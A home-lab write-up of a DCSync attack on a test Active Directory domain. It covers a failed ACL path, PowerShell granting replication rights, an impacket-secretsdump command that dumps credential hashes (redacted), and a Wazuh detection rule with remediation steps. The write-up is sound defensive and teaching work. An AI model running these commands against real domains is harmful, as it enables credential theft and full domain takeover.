# Lab 6 — DCSync (Credential Replication Abuse)

**MITRE ATT&CK:** T1003.006 — OS Credential Dumping: DCSync
**Wazuh rule:** `100450` (level 14)
**Telemetry:** Windows Security 4662 (Directory Service Access)

---

## Summary

DCSync abuses the Active Directory replication protocol (DRSUAPI /
`IDL_DRSGetNCChanges`). Any principal holding the two replication extended
rights on the domain object can ask a domain controller to "replicate" secrets
to it, exactly as a second DC would. The result is every account's password
hash, including **krbtgt** — the seed for Golden Tickets — without ever logging
in to the DC or touching LSASS.

This lab starts from a low-privilege foothold (`jcarter`, cracked in earlier
labs), attempts the planted ACL path from Lab 5, hits a real-world Active
Directory defense that silently killed that path, pivots to the direct
replication-rights vector, dumps the domain, and builds a detection that
separates a malicious DCSync from the legitimate DC-to-DC replication that looks
identical on the wire.

---

## Attack

### Starting position

- Foothold account `jcarter` (domain user, creds from Labs 1–2).
- Target: `DC01.lab.local` (10.10.10.10).

### Attempt 1 — the Lab 5 ACL path (failed, and that's the lesson)

Lab 5 planted `jcarter --GenericAll--> sbrooks`, with `sbrooks` added to Domain
Admins. The plan was to reset `sbrooks`'s password and inherit Domain Admin.
Every tool refused:

```
bloodyAD   -> LDAPModifyException: Password can't be changed
net rpc    -> Access is denied
impacket   -> jcarter is not allowed to set the password of the target
```

**Root cause: AdminSDHolder / SDProp.** `sbrooks` is a Domain Admin, so it is a
*protected* account (`adminCount=1`). About every 60 minutes the SDProp process
overwrites the ACL on every protected object with the ACL from the
`AdminSDHolder` container, stripping any ACE that isn't supposed to be there.
The planted `GenericAll` had already been wiped. You cannot persist an ACL on a
protected account, and an ACE reappearing on `AdminSDHolder` itself is a classic
persistence red flag.

Confirming it:

```powershell
Get-ADUser sbrooks -Properties adminCount
# adminCount : 1
```

### Attempt 2 — direct replication rights (the realistic vector)

In the real world DCSync rarely comes from a protected account. It comes from an
over-privileged *regular* account that was granted replication rights directly
on the domain object, often by accident (a service account, a misapplied
delegation). Reproduced here by granting `jcarter` the two replication extended
rights on the domain head:

| Right | GUID |
|-------|------|
| DS-Replication-Get-Changes | `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` |
| DS-Replication-Get-Changes-All | `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` |

```powershell
# On DC01 — intentional misconfiguration
$domainDN = (Get-ADDomain).DistinguishedName
$sid = (Get-ADUser jcarter).SID
$acl = Get-Acl "AD:$domainDN"
foreach ($guid in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2') {
    $ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
        [System.Security.Principal.SecurityIdentifier]$sid,
        'ExtendedRight','Allow',[guid]$guid)
    $acl.AddAccessRule($ace)
}
Set-Acl "AD:$domainDN" $acl
```

SDProp does **not** touch the domain object, so this grant persists.

### Dump

```bash
impacket-secretsdump 'lab.local/jcarter:Winter2026!'@10.10.10.10 -just-dc
```

Result: every account's NTLM hash and Kerberos keys, including krbtgt:

```
Administrator:500:aad3b...:<REDACTED>:::
krbtgt:502:aad3b...:<REDACTED-krbtgt-NT-hash>:::
...
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:<REDACTED>
```

> krbtgt's hash is the Golden Ticket seed. At this point the domain is fully
> compromised — see Lab 7.

---

## Detection

### Telemetry

Event **4662 (An operation was performed on an object)** on the DC, with the
replication right GUIDs in the `Properties` field. This requires Directory
Service Access auditing (set in the lab audit-policy GPO).

### The decisive nuance

Legitimate DC-to-DC replication generates the **identical** 4662 — same GUIDs,
same access. During the attack the DC logged two 4662 events with the same
`1131f6aa-...` property:

- `subjectUserName = jcarter` — the attack
- `subjectUserName = DC01$` — the DC replicating normally

The only reliable discriminator is the **actor**. Real replication is performed
by machine accounts (`$`). A DCSync from a *user* account is the signal, so the
rule negates machine accounts.

### Rule

```xml
<rule id="100450" level="14">
  <if_sid>60103</if_sid>
  <field name="win.system.eventID">^4662$</field>
  <field name="win.eventdata.properties" type="pcre2">1131f6aa-9c07-11d1-f79f-00c04fc2dcd2|1131f6ad-9c07-11d1-f79f-00c04fc2dcd2</field>
  <field name="win.eventdata.subjectUserName" negate="yes" type="pcre2">\$$</field>
  <description>DCSync - directory replication rights used by non-machine account $(win.eventdata.subjectUserName) (credential theft / domain compromise)</description>
  <mitre><id>T1003.006</id></mitre>
  <group>ad_lab,credential_access,attack_detection,</group>
</rule>
```

Anchored on `60103` (the AUDIT_SUCCESS grouper), not `60106` — a 4662 success
rides up to `60103` and terminates there, the same rule-tree lesson from the
Kerberoasting lab. Validate and reload:

```bash
/var/ossec/bin/wazuh-analysisd -t
systemctl restart wazuh-manager
```

---

## Key findings

1. **AdminSDHolder is a real defense, learned the hard way.** You cannot persist
   an ACL-based path on a Domain Admin; SDProp reverts it within ~60 minutes.
   This forces attackers toward non-protected over-privileged accounts, which is
   exactly the realistic DCSync vector.
2. **Legitimate and malicious DCSync are indistinguishable except for the
   actor.** The machine-account negate is the entire detection. A rule keyed on
   the GUID alone would alert on every normal replication cycle.
3. **Honey-object canaries do not cover DCSync.** The Lab 5 read-canary (rule
   `100440`) never fired here — DRSUAPI replication is not an LDAP property read,
   so it takes a different audit path. A coverage gap worth knowing: deception
   tuned for one technique does not automatically catch another.
4. **This is "game over."** krbtgt plus every account hash means Golden Tickets,
   Silver Tickets, and Pass-the-Hash across the domain.

---

## Remediation

- **Remove the misconfiguration:** strip `jcarter`'s two replication ACEs from
  the domain object. Audit the domain head for any non-DC principal holding
  `DS-Replication-Get-Changes*` (BloodHound's "Transitive Object Control" /
  `GetChanges` queries find these).
- **Rotate krbtgt twice** (two resets, allowing replication between them) to
  invalidate any Golden Tickets forged from the dumped key.
- **Keep the detection:** rule `100450` is a permanent high-value alert. Pair it
  with alerting on changes to the domain-head ACL and to `AdminSDHolder`.

--
